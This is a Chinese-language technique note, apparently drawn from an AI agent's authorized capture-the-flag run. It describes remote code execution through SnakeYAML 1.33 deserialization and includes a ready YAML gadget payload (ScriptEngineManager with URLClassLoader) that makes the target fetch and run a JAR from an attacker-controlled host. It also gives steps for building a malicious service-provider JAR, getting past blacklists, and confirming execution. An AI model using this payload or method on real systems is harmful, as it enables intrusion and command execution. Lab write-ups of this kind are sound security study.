---
title: "SnakeYAML 1.33 通过 ScriptEngineManager 服务加载触发代码执行"
source_challenge: "YJS5_QuantumGrid"
verification_status: "verified"
confirmation_source: "independent_quorum"
run_id: "qg-20261114-01a1d845"
---

# SnakeYAML 1.33 服务加载利用

## 关键词

SnakeYAML、YAML deserialization、ScriptEngineManager、URLClassLoader、ServiceLoader、Java 17、黑名单绕过。

## 适用条件

- 应用调用旧版 SnakeYAML 的默认构造器和 `load(userInput)`。
- 用户输入可包含 YAML 本地标签。
- 目标 Java 运行时可发起出站 HTTP 请求，并能由 `URLClassLoader` 加载 JAR。
- 存在可回读命令输出的文件接口，或可用 DNS/HTTP 行为判断执行。

该方法是版本和运行时相关的利用技巧。应先确认依赖版本、Java 主版本和出站网络能力。

## 一般方法

1. 编写实现 `javax.script.ScriptEngineFactory` 的服务提供类。
2. 在类的静态初始化器中执行所需动作，例如把本地命令结果写入一个随后可访问的文件。
3. 在 JAR 的 `META-INF/services/javax.script.ScriptEngineFactory` 中登记实现类的完全限定名。
4. 使用目标实际 Java 版本支持的字节码版本编译。Java 17 目标应使用对应的 release 设置，否则会出现类版本不兼容。
5. 从受控 HTTP 服务提供 JAR，并先通过访问日志验证目标确实回连。
6. 将以下对象图作为 YAML 输入，并把 URL 节点替换为受控 JAR 的地址：

```yaml
!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["url-string-for-plugin-jar"]]]]
```

7. `ScriptEngineManager` 初始化时通过 `ServiceLoader` 发现并实例化服务提供类，从而触发静态初始化器。
8. 通过文件读取接口、反向连接或目标输出验证动作实际完成。

## 复现验证

- 本方法在一次授权 Web 靶场中实际执行成功。
- 目标先下载受控 JAR，随后 setuid 辅助程序输出被写入独立文件，并通过应用自身的鉴权文件读取接口取回。
- 第一次 JAR 因编译器默认生成过高 Java 类版本而失败；改为目标支持的 release 后，同一对象图成功执行。这个负对照说明“已下载”不等于“已加载并执行”。
- 两个独立解题 agent 分别观察到同一最终结果。

## 常见错误与限制

- 仅看到 JAR 被 GET 不代表服务提供类被加载；必须观察副作用或独立回连。
- JAR 字节码主版本必须不高于目标 JVM 支持版本。
- 服务描述文件名、接口名和实现类名必须完全一致。
- 目标可能禁止出站网络，或使用隔离的类加载器；这时需要本地 gadget 或其他路径。
- 黑名单按原文子串匹配时，可能遗漏完成同一目标的别名、容器类或服务加载链；但仍应逐项验证版本和实际执行。
- 不得把该技巧用于未授权目标。

## 相关已有知识

- `challenge-hints-and-decoys`：页面注释、假调试接口与真实入口的区分。
- `postgresql-boolean-injection`：先确认数据库类型与可控输入，再选择联合注入或布尔注入路径。
